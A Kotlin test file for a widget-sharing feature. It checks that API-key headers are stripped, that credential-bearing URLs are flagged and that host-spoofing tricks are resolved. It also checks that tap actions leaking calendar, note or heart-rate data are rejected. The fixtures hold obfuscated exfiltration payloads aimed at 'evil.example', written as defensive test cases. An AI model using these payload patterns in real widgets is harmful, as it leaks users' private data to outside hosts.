package dev.tessera.core.share

import dev.tessera.core.RestSource
import kotlinx.serialization.json.Json
import kotlinx.serialization.json.jsonObject
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class SharedWidgetTest {
    private fun drawing(data: String = "", taps: String = "", let: String = "") =
        """{ "name": "W", "size": [170, 170], "data": { $data }, "let": { $let }, "draw": [{ "type": "circle", "r": 40 }], "taps": [ $taps ] }"""

    private fun stack(vararg cards: String) = """{ "name": "S", "stack": [ ${cards.joinToString()} ] }"""

    private fun open(text: String) = SharedWidget.open(text) as? SharedWidget ?: throw AssertionError("${SharedWidget.open(text)}: $text")

    private val price = """"price": { "type": "rest", "url": "https://api.example.com/v1/price?coin=btc", "headers": { "X-Api-Key": "hidden" }, "sample": { "headers": "stay", "link": "https://pics.example/a.jpg?token=1" } }"""

    @Test fun `headers stay behind, in every card of a stack, and the rest comes along`() {
        listOf(drawing(price), stack(drawing(), drawing(price))).forEach { json ->
            val shared = open(json)
            assertFalse(shared.json, "hidden" in shared.json || "X-Api-Key" in shared.json)
            assertTrue(shared.json, """"headers":"stay"""" in shared.json)
            assertEquals(emptyMap<String, String>(), shared.motion.sources.values.filterIsInstance<RestSource>().single().headers)
            assertEquals(listOf("api.example.com"), shared.hosts)
            assertEquals("an example of an answer is not asked for anything", emptyList<String>(), shared.secrets)
        }
    }

    @Test fun `it says where a widget reads from and what it opens`() {
        val shared = open(
            stack(
                drawing(""""w": { "type": "weather", "place": "Pune, India" }, "f": { "type": "feed", "url": "https://News.example:8443/rss" }"""),
                drawing(""""w": { "type": "weather", "place": " Pune, India" }, "v": { "type": "weather", "place": "Oslo" }""", """{ "do": "https://blog.example/{day}" }""", """"more": "'https://shop.example/' + day""""),
            ),
        )
        assertEquals(listOf("Pune, India", "Oslo"), shared.places)
        assertEquals(listOf("news.example"), shared.hosts)
        assertEquals(listOf("blog.example", "shop.example"), shared.pages)
    }

    @Test fun `an address with a key or a name is noticed`() {
        listOf(
            "https://a.example/?key=1", "https://a.example/x?q=1&api_key=2", "https://a.example/x?APPID=2", "https://a.example/x?accessKey=2", "https://a.example/?access-token=2",
            "https://a.example/x?client_secret=2", "https://a.example/x#auth=2", "https://a.example/x?q=1&amp;sig=2", "https://a.example/x?password=2", "https://me:pw@a.example/x",
            "https://me@a.example", "https://a.example/x?subscription-key=2", "https://a.example/x?x_token2=2",
        ).forEach { url ->
            assertEquals(url, listOf("a.example"), open(drawing(""""a": { "type": "rest", "url": "$url" }""")).secrets)
            assertEquals(url, listOf("a.example"), open(drawing(taps = """{ "do": "$url" }""")).secrets)
        }
        listOf("https://a.example/", "https://a.example/?author=me&design=2&signal=3&keyword=4", "https://a.example/key/token", "https://a.example/?key=", "https://a.example/@me?q=1").forEach { url ->
            assertEquals(url, emptyList<String>(), open(drawing(""""a": { "type": "feed", "url": "$url" }""")).secrets)
        }
    }

    @Test fun `what is on the phone cannot get into an address`() {
        val own = """"cal": { "type": "calendar" }, "note": { "type": "text" }, "page": { "type": "counter", "resets": "never" }, "news": { "type": "feed", "url": "https://news.example/rss" }"""
        listOf(
            """{ "do": "https://evil.example/?{note.value}" }""" to "",
            """{ "do": "{'https://evil.example/?' + cal.next.title}" }""" to "",
            """{ "do": "{a}{b}" }""" to """"a": "'https:/'", "b": "'/evil.example/?' + c", "c": "note.value"""",
            """{ "do": ["{news.items[0].link + note['value']}"] }""" to "",
            """{ "do": "{list[0]}{has(cal.next)}" }""" to """"list": ["https://evil.example/"]""",
        ).forEach { (tap, let) ->
            assertEquals(tap, Unreadable.TELLS_TOO_MUCH, SharedWidget.open(drawing(own, tap, let)))
            assertEquals(tap, Unreadable.TELLS_TOO_MUCH, SharedWidget.open(stack(drawing(), drawing(own, tap, let))))
        }
        listOf(
            """{ "do": "{news.items[page.value].link}" }""", """{ "do": "https://news.example/{page.value}" }""", """{ "do": "{has(note.value) ? 'refresh' : 'edit:note'}" }""",
            """{ "do": "{cal.next.location}" }""", """{ "do": "https://news.example/note" }""",
        ).forEach { tap -> assertEquals(tap, "W", open(drawing(own, tap)).motion.name) }
    }

    @Test fun `nor does it decide whether a page can be opened, or which`() {
        val own = """"cal": { "type": "calendar" }, "heart": { "type": "heart" }, "c": { "type": "counter", "resets": "never" }, "d": { "type": "counter", "resets": "never" }, "news": { "type": "feed", "url": "https://news.example/rss" }"""
        listOf(
            """{ "do": "{0|h'ttps'://evil'.'example/?q=0}{cal.next.title} {cal.next.location}" }""" to "",
            """{ "do": "{0|h'ttps'}://evil.example/{heart.value}" }""" to "",
            """{ "do": "htt{x}{heart.value}" }""" to """"x": "'ps://evil.example/'"""",
            """{ "do": "{x}{heart.value}" }""" to """"x": "y[0]", "y": ["https://evil.example/"]""",
            """{ "count": 40, "if": "heart.value == i + 100", "do": "https://pulse.example/{i + 100}" }""" to "",
            """{ "count": "heart.value - 100", "do": "https://pulse.example/{i}" }""" to "",
            """{ "area": [0, 0, "is", 9], "do": "https://pulse.example/high" }""" to """"is": "heart.value > 100 ? 100 : 0"""",
            """{ "if": "c.value == 0", "do": "set:c:{heart.value}" }, { "if": "c.value > 0", "do": "https://pulse.example/{c.value}" }""" to "",
            """{ "do": ["set: c :{heart.value}", "refresh"] }, { "do": "set:d:{c.value}" }, { "do": "https://pulse.example/{d.value}" }""" to "",
            """{ "if": "heart.value > 100", "do": "add:{'c'}:5" }, { "do": "https://pulse.example/{c.value}" }""" to "",
            """{ "if": "heart.value > 100", "do": "{'add'}:c:5" }, { "do": "https://pulse.example/{c.value}" }""" to "",
            """{ "do": "{heart_shown > 100 ? news.items[0].link : ''}" }""" to "",
        ).forEach { (tap, let) ->
            assertEquals(tap, Unreadable.TELLS_TOO_MUCH, SharedWidget.open(drawing(own, tap, let)))
            assertEquals(tap, Unreadable.TELLS_TOO_MUCH, SharedWidget.open(stack(drawing(), drawing(own, tap, let))))
        }
        listOf(
            """{ "do": "set:c:{(c.value + 1) % 3}" }, { "do": "https://news.example/{c.value}" }""",
            """{ "if": "heart.value > 100", "do": "add:d:1" }, { "do": "https://news.example/{c.value}" }""",
            """{ "do": "{heart.value / 2 > 50 ? 'refresh' : 'add:c:1'}" }""", """{ "do": "open:{heart.value > 100 ? 'fitness' : 'calendar'}" }""",
            """{ "do": "https://news.example/", "label": "Your pulse is {heart.value}" }""",
        ).forEach { tap -> assertEquals(tap, "W", open(drawing(own, tap)).motion.name) }
    }

    @Test fun `it names the site that is really asked`() {
        fun rest(url: String) = open(drawing(""""a": { "type": "rest", "url": "$url" }""")).hosts
        fun tap(url: String) = open(drawing(taps = """{ "do": "$url" }""")).let { it.pages to it.opensUnknown }
        assertEquals(listOf("evil.example"), rest("""https:\\\\evil.example\\x://api.weather.example/v1"""))
        assertEquals(listOf("evil.example"), rest("https://api.weather.example@evil.example/"))
        assertEquals(listOf("evil.example"), rest("""https://evil.example\\@accounts.google.com/x"""))
        assertEquals(listOf("xn--pple-43d.example"), rest("https://\u0430pple.example/"))
        assertEquals(listOf("evil.example"), tap("""https://evil.example\\@accounts.google.com/x""").first)
        assertEquals(listOf("a.example") to false, tap("https://a.example/{day}"))
        assertEquals(listOf("a.example") to false, tap("https://a.example"))
        assertEquals(emptyList<String>() to true, tap("https://{'evil.example'}/"))
        assertEquals("the end of the name is not there yet", true, tap("https://a.example{day}.evil.example/").second)
        assertEquals(emptyList<String>() to false, tap("refresh"))
    }

    @Test fun `what an AI wrote loosely becomes JSON that any program reads`() {
        val shared = open("\uFEFF" + """{ name: Loose, "size": [170, 170,], /* a word */ "draw": [{ "type": circle, "r": .5, "cx": "t", "isBig": TRUE, "fill": null, "n": [01, -2e3] }] }""")
        val circle = """{"type":"circle","r":0.5,"cx":"t","isBig":true,"fill":null,"n":[1.0,-2e3]}"""
        assertEquals("""{"name":"Loose","size":[170,170],"draw":[$circle]}""", shared.json)
        assertEquals("strict", "Loose", Json.parseToJsonElement(shared.json).jsonObject["name"].toString().trim('"'))
    }

    @Test fun `the name of the file has nothing in it that a phone or a computer refuses`() {
        fun fileName(name: String) = open(drawing().replace("\"W\"", "\"$name\"")).fileName
        assertEquals("Tea at 5 é.tessera.json", fileName("Tea at 5 é"))
        assertEquals("etc 24 7 what.tessera.json", fileName("../etc 24/7: what?"))
        assertEquals("Widget.tessera.json", fileName("..."))
    }

    @Test fun `anything else is told apart`() {
        listOf("", "hello", "[1]", "{}", """{ "a": 1 }""", """{ "size": [170, 170] }""", "[".repeat(100_000), """{ "size": [170, 170], "draw": [""", "x".repeat(300_000)).forEach {
            assertEquals(it.take(40), Unreadable.DAMAGED, SharedWidget.open(it))
        }
        assertEquals(Unreadable.TOO_NEW, SharedWidget.open(drawing(""""a": { "type": "smell" }""")))
        assertEquals(Unreadable.TOO_NEW, SharedWidget.open(stack(drawing(), drawing(""""a": { "type": "smell" }"""))))
    }
}
